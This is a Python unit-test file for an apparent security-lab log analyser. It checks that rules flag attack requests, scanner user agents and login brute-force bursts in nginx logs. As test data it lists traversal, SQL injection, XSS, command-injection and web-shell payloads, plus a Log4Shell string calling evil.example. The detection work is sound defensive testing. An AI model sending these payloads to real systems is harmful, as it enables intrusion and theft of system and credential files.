import tempfile
import unittest
from pathlib import Path
from urllib.parse import quote

from socagent_lab.generate import generate_run
from socagent_lab.parser import parse_run
from socagent_lab.profile import EnvironmentProfile
from socagent_lab.rules import run_rules
from socagent_lab.scenarios import ALL_SCENARIOS

LINE = '198.51.100.7 - - [04/Nov/2026:11:58:{s:02d} +0000] "GET {path} HTTP/1.1" 200 100 "-" "{ua}"\n'
BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0"


def rule_ids(paths, ua=BROWSER):
    d = Path(tempfile.mkdtemp())
    (d / "nginx_access.log").write_text("".join(LINE.format(s=i, path=p, ua=ua) for i, p in enumerate(paths)), encoding="utf-8")
    return {f.rule_id for f in run_rules(parse_run(d, 2026), EnvironmentProfile()).findings}


# Written from general knowledge of the attack classes (OWASP), NOT copied from any dataset used for the independent check.
ATTACKS = {
    "traversal": ["/download?file=../../../../etc/passwd", "/view?p=..%2f..%2f..%2fwindows%2fwin.ini", "/img?f=/proc/self/environ"],
    "double encoded traversal": ["/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd"],
    "sql injection": ["/item?id=1+union+select+user,pass+from+users", "/item?id=1'+or+'1'='1",
                      "/item?id=1;+select+sleep(5)", "/item?q=x'+and+'a'='a", "/p?x=1/**/union/**/select/**/1"],
    "xss": ["/s?q=<script>alert(1)</script>", "/s?q=<img+src=x+onerror=alert(1)>", "/s?u=javascript:alert(1)",
            "/s?q=%22%3E%3Csvg%20onload%3Dalert(1)%3E"],
    "command injection": ["/ping?host=8.8.8.8;cat+/etc/hosts", "/ping?host=8.8.8.8|id", "/x?c=$(whoami)"],
    "web shell": ["/uploads/a.php?cmd=whoami", "/uploads/a.php?exec=id"],
    "code evaluation": ["/x?c=eval(base64_decode('abc'))", "/cgi-bin/php?-d+allow_url_include=on"],
    "log4shell": ["/?x=${jndi:ldap://evil.example/a}"],
    "scanner probes": ["/i?view=a'b\"c'd\"", "/i?x=(9696274*9944323)", "/i?ns=\"netsparker(0x0001)"],
}
BENIGN = ["/search?q=rock+'n'+roll", "/search?q=%22blue+shoes%22", "/search?q=\"shoes\"", "/item?id=5&name=select",
          "/blog/how-to-use-union-types-in-typescript", "/products?category=shoes&sort=price&page=2", "/search?q=alert+me",
          "/search?q=O'Brien", "/a/b/c.js", "/static/css/main.css?v=3", "/search?q=cat+and+dog", "/forum?topic=sql+basics",
          "/api/items?filter=price>10", "/docs/etc-guide", "/contact?name=Jean-Luc&id=42"]


class Signatures(unittest.TestCase):
    def test_every_attack_class_is_detected(self):
        for cls, paths in ATTACKS.items():
            for p in paths:
                self.assertIn("web_exploit", rule_ids([p]), f"{cls}: {p}")

    def test_encoded_variants_of_an_attack_are_detected_too(self):
        self.assertIn("web_exploit", rule_ids(["/s?q=" + quote("<script>alert(1)</script>", safe="")]))

    def test_ordinary_requests_are_not_flagged(self):
        for p in BENIGN:
            self.assertEqual(rule_ids([p]) & {"web_exploit", "web_scan", "web_scanner_agent"}, set(), p)

    def test_no_benign_scenario_in_the_lab_is_flagged_by_a_web_rule(self):
        web = {"web_scan", "web_exploit", "web_data_exposure", "web_scanner_agent"}
        for scenario in sorted(ALL_SCENARIOS):
            for seed in (0, 1):
                with tempfile.TemporaryDirectory() as tmp:
                    labels = generate_run(scenario, seed, Path(tmp), False)
                    if labels["expected_verdict"] != "benign":
                        continue
                    ids = {f.rule_id for f in run_rules(parse_run(Path(tmp) / labels["run_id"], 2026), EnvironmentProfile()).findings}
                    self.assertEqual(ids & web, set(), f"{scenario}-s{seed}")


class ScannerAgent(unittest.TestCase):
    def test_known_scanners_are_found_by_user_agent(self):
        for ua in ("w3af.org", "sqlmap/1.7.2#stable (https://sqlmap.org)", "Mozilla/5.00 (Nikto/2.1.6)",
                   "Mozilla/5.0 zgrab/0.x", "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)"):
            self.assertIn("web_scanner_agent", rule_ids(["/", "/a"], ua=ua), ua)

    def test_ordinary_clients_and_crawlers_are_not_scanners(self):
        for ua in (BROWSER, "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
                   "python-requests/2.31.0", "curl/8.0.1", "Mozilla/5.0 (compatible; AhrefsBot/7.0)"):
            self.assertNotIn("web_scanner_agent", rule_ids(["/", "/a"], ua=ua), ua)

    def test_the_finding_is_verifiable_and_mapped_to_mitre(self):
        d = Path(tempfile.mkdtemp())
        (d / "nginx_access.log").write_text("".join(LINE.format(s=i, path=f"/p{i}", ua="w3af.org") for i in range(5)), encoding="utf-8")
        f = [x for x in run_rules(parse_run(d, 2026), EnvironmentProfile()).findings if x.rule_id == "web_scanner_agent"][0]
        self.assertEqual(f.techniques, ["T1595.002"])
        self.assertEqual(len(f.evidence), 5)


def post_ids(path, n, gap_seconds=1, status=200):
    d = Path(tempfile.mkdtemp())
    lines = "".join(
        '198.51.100.7 - - [04/Nov/2026:{h:02d}:{m:02d}:{s:02d} +0000] "POST {p} HTTP/1.1" {st} 100 "-" "{ua}"\n'.format(
            h=10 + (i * gap_seconds) // 3600, m=(i * gap_seconds) // 60 % 60, s=(i * gap_seconds) % 60, p=path, st=status, ua=BROWSER)
        for i in range(n))
    (d / "nginx_access.log").write_text(lines, encoding="utf-8")
    return [f for f in run_rules(parse_run(d, 2026), EnvironmentProfile()).findings if f.rule_id == "web_login_bruteforce"]


class LoginBruteForce(unittest.TestCase):
    def test_a_burst_of_login_posts_is_flagged(self):
        for path in ("/wp-login.php", "/login", "/user/login", "/xmlrpc.php", "/administrator/index.php", "/api/v1/auth"):
            found = post_ids(path, 30)
            self.assertEqual(len(found), 1, path)
            self.assertEqual(found[0].techniques, ["T1110.001"])

    def test_a_few_logins_are_normal(self):
        self.assertEqual(post_ids("/login", 3), [])

    def test_the_same_volume_to_a_non_login_endpoint_is_not_flagged(self):
        self.assertEqual(post_ids("/api/events", 200), [])
        self.assertEqual(post_ids("/blog/login-tips", 200), [])

    def test_a_slow_trickle_is_not_a_burst(self):
        self.assertEqual(post_ids("/login", 30, gap_seconds=600), [])

    def test_redirects_after_the_burst_are_mentioned(self):
        found = post_ids("/wp-login.php", 25, status=302)
        self.assertIn("redirects", found[0].summary)


if __name__ == "__main__":
    unittest.main()
